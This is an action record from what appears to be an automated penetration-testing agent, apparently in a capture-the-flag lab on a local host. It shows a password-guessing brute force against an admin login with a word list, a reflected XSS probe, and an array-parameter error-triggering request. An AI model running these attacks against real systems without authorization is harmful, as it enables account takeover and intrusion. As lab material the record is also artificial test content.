# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"brute_admin_pwd","params":{"concurrent":10,"content-type":"application/x-www-form-urlencoded","form":{"password":"{{params(p)}}","username":"admin"},"fuzztag":true,"max-body-size":300,"max-requests":40,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php","variables":{"p":["admin","admin123","password","password1","123456","12345678","letmein","qwerty","toor","P@ssw0rd","Password1","Passw0rd","secret","xbow","XBOW","xbow123","test","test123","demo","changeme","admin@123","admin1234","administrator","welcome","iloveyou","monkey","dragon","master","superman","111111","abc123","adminpass","Admin123","Admin@123","xbow2024","security","pentest","flag","xbowapp","root"]}},"reason":"对 admin 账号字典爆破","tool_name":"do_http_request"},{"identifier":"login_xss_reflect","params":{"body":"username=%3Cscript%3Ealert(1)%3C%2Fscript%3E%22%3Etest\u0026password=x","content-type":"application/x-www-form-urlencoded","max-body-size":3000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"核实 username 回显是否被 htmlspecialchars 编码","tool_name":"do_http_request"},{"identifier":"contact_array_error","params":{"body":"name%5B%5D=a\u0026email%5B%5D=b\u0026message%5B%5D=c","content-type":"application/x-www-form-urlencoded","max-body-size":3000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/contact.php"},"reason":"contact.php 数组参数触发错误看代码路径","tool_name":"do_http_request"}],"identifier":"admin_password_bruteforce"}
```

